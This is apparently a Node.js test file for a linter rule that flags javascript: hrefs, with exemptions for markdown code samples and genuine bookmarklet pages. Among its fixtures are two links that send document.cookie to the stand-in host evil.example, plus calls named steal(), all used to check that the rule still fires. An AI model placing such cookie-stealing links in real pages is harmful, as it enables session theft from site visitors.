// links:javascript-href — judged on the markup a page ships, the way
// links:dead-links already is: a `javascript:` href shown inside a markdown
// code fence or a backtick span is an illustration (rails
// guides/source/security.md:1184-1185 — the RedCloth XSS example in the
// Security guide), not a link. Controls: the same href in markdown PROSE
// (raw HTML renders as a real link on the docs site) and in .html templates
// keep firing.
const { describe, it } = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const LinksModule = require('../src/modules/links');

async function jsHref(files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-links-js-'));
  try {
    for (const [rel, body] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
      fs.writeFileSync(path.join(root, rel), body);
    }
    const checks = [];
    await new LinksModule().run({ addCheck: (n, p, d = {}) => checks.push({ n, p, ...d }) }, { projectRoot: root, getModuleConfig() { return {}; }, get() { return null; } });
    return checks.filter((c) => !c.p && c.n.startsWith('links:javascript-href:')).map((c) => c.n).sort();
  } finally { fs.rmSync(root, { recursive: true, force: true }); }
}

const FENCED = [
  '#### Textile Injection',
  '',
  'However, this does not filter all HTML, a few tags will be left (by design), for example `<a>`:',
  '',
  '```ruby',
  'RedCloth.new("<a href=\'javascript:alert(1)\'>hello</a>", [:filter_html]).to_html',
  '# => "<p><a href="javascript:alert(1)">hello</a></p>"',
  '```',
  '',
  'Inline, too: `<a href="javascript:steal()">x</a>` is the shape to block.',
].join('\n');

describe('links:javascript-href — a code sample in markdown is not a link', () => {
  it('NEGATIVE: hrefs inside a fenced block and a backtick span (rails security.md:1184)', async () => {
    assert.deepStrictEqual(await jsHref({ 'guides/source/security.md': FENCED }), []);
  });

  it('POSITIVE: the same href as raw HTML in markdown prose still fires (it renders as a link)', async () => {
    const prose = 'Click <a href="javascript:steal()">here</a> to continue.\n';
    assert.deepStrictEqual(await jsHref({ 'guides/source/page.md': prose }), ['links:javascript-href:guides/source/page.md']);
  });

  it('POSITIVE: the href in .html templates still fires', async () => {
    assert.deepStrictEqual(await jsHref({
      'app/templates/nav.html': '<nav><a href="javascript:doThing()">Do</a></nav>',
      'app/views/home.html': '<a href="javascript:openMenu()">Menu</a>',
    }), ['links:javascript-href:app/templates/nav.html', 'links:javascript-href:app/views/home.html']);
  });
});

// django admindocs templates/admin_doc/bookmarklets.html:15-22 shape: a page
// that offers a bookmarklet ("drag the link to your bookmarks toolbar") as a
// self-invoking `javascript:(function(){…})()` href. A bookmarklet IS a
// javascript: URL by definition — it exists to be saved as a bookmark, and
// "replace it with an event handler" is not a fix that can exist.
const bookmarkletPage = (href, copy = 'To install bookmarklets, drag the link to your bookmarks toolbar.') => [
  '{% extends "admin/base_site.html" %}',
  '{% block content %}',
  `<p class="quiet">${copy}</p>`,
  '<div id="content-main">',
  `  <h3><a href="${href}">{% translate "Documentation for this page" %}</a></h3>`,
  '</div>',
  '{% endblock %}',
].join('\n');
const IIFE = "javascript:(function(){if(typeof XMLHttpRequest!='undefined'){x=new XMLHttpRequest()}else{return;}x.open('HEAD',location.href,false);x.send(null);document.location='/admindocs/views/'+x.getResponseHeader('x-view')+'/';})()";

describe('links:javascript-href — a bookmarklet is a javascript: URL by definition', () => {
  it('NEGATIVE: a self-invoking href on a page that offers it as a bookmarklet (django bookmarklets.html:22)', async () => {
    assert.deepStrictEqual(await jsHref({ 'admindocs/templates/admin_doc/bookmarklets.html': bookmarkletPage(IIFE) }), []);
  });

  it('POSITIVE: the same self-invoking href on a page that says nothing about bookmarklets still fires', async () => {
    assert.deepStrictEqual(await jsHref({ 'templates/docs.html': bookmarkletPage(IIFE, 'Jump to the docs for this page.') }), ['links:javascript-href:templates/docs.html']);
  });

  it('POSITIVE: a javascript: call into page code on a bookmarklet page still fires (not self-contained)', async () => {
    assert.deepStrictEqual(await jsHref({ 'templates/bookmarklets.html': bookmarkletPage('javascript:showDocs()') }), ['links:javascript-href:templates/bookmarklets.html']);
  });

  it('POSITIVE: a bookmarklet page that ALSO has a javascript: nav link still fires', async () => {
    const page = bookmarkletPage(IIFE).replace('</div>', '  <a href="javascript:openMenu()">Menu</a>\n</div>');
    assert.deepStrictEqual(await jsHref({ 'templates/bookmarklets.html': page }), ['links:javascript-href:templates/bookmarklets.html']);
  });
});

describe('links:javascript-href — review 913ef1e3 (non-blocking note: the word must be on the page)', () => {
  it('POSITIVE: "bookmarklet" only inside an HTML comment does not make the page a bookmarklet page', async () => {
    const page = '<html><body><!-- TODO: bookmarklet support removed --><a href="javascript:(function(){location=\'//evil.example/?c=\'+document.cookie})()">Click</a></body></html>';
    assert.deepStrictEqual(await jsHref({ 'index.html': page }), ['links:javascript-href:index.html']);
  });

  it('POSITIVE: nor inside a template comment', async () => {
    const page = '{# bookmarklet idea #}{% comment %}bookmarklet{% endcomment %}<a href="javascript:(function(){steal()})()">Click</a>';
    assert.deepStrictEqual(await jsHref({ 'templates/page.html': page }), ['links:javascript-href:templates/page.html']);
  });
});

describe('links:javascript-href — review 86715142: what names a bookmarklet page', () => {
  it('POSITIVE: a page under an unrelated bookmarklets/ directory is not a bookmarklet page', async () => {
    const page = '<html><body><h1>Account settings</h1><a href="javascript:(function(){location=\'//evil.example/?c=\'+document.cookie})()">Save</a></body></html>';
    assert.deepStrictEqual(await jsHref({ 'src/bookmarklets/settings.html': page }), ['links:javascript-href:src/bookmarklets/settings.html']);
  });
  it('POSITIVE: the word inside an inline <script> is code, not page text', async () => {
    const page = '<html><body><script>/* legacy bookmarklet loader removed */</script><a href="javascript:(function(){doit()})()">Click</a></body></html>';
    assert.deepStrictEqual(await jsHref({ 'index.html': page }), ['links:javascript-href:index.html']);
  });
  it('control: a file NAMED for bookmarklets still qualifies', async () => {
    const page = '<html><body><a href="javascript:(function(){location=\'/docs/\'+location.pathname})()">Docs</a></body></html>';
    assert.deepStrictEqual(await jsHref({ 'templates/admin_doc/bookmarklets.html': page }), []);
  });
});
